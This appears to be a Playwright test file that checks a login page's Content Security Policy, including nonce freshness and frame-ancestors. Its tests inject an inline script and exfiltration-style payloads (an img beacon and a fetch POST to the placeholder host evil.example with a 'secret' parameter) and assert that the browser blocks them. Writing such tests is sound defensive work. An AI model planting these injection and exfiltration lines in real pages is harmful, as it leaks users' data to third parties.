// These tests want the browser to block something, so they use the normal "test".
import { expect, test, type Page } from "@playwright/test";
import { listenForBlocked } from "./test";

/** Our real login page, but somebody managed to put something into it. */
async function openLoginWith(page: Page, foreignHtml: string) {
  await page.route("**/login", async (route) => {
    const answer = await route.fetch();
    const html = (await answer.text()).replace("</body>", `${foreignHtml}</body>`);
    return route.fulfill({ response: answer, body: html });
  });
  const blocked = await listenForBlocked(page);
  await page.goto("/login");
  await expect(page.getByRole("button", { name: "Log in" })).toBeVisible();
  return blocked;
}

test("a foreign script in our page does not run", async ({ page }) => {
  const blocked = await openLoginWith(page, "<script>document.title = 'hacked'</script>");
  await expect.poll(() => blocked).toEqual(["script-src-elem: inline"]);
  await expect(page).not.toHaveTitle("hacked");
});

test("our page can't send anything to a foreign address", async ({ page }) => {
  const blocked = await openLoginWith(page, "<img src='https://evil.example/?secret=1'>");
  await expect.poll(() => blocked).toEqual(["img-src: https://evil.example/?secret=1"]);

  const sent = page.evaluate(() => fetch("https://evil.example/", { method: "POST" }));
  await expect(sent).rejects.toThrow();
  await expect.poll(() => blocked.at(-1)).toBe("connect-src: https://evil.example/");
});

test("every visit gets its own secret number", async ({ request }) => {
  const numbers = new Set<string>();
  for (const address of ["/login", "/login", "/record", "/dashboard"]) {
    const answer = await request.get(address);
    const policy = answer.headers()["content-security-policy"];
    const number = /'nonce-([^']+)'/.exec(policy)?.[1] ?? "";
    expect(number.length).toBeGreaterThan(20);
    expect(await answer.text()).toContain(`nonce="${number}"`);
    expect(policy).toContain("frame-ancestors 'none'");
    numbers.add(number);
  }
  expect(numbers.size).toBe(4);
});
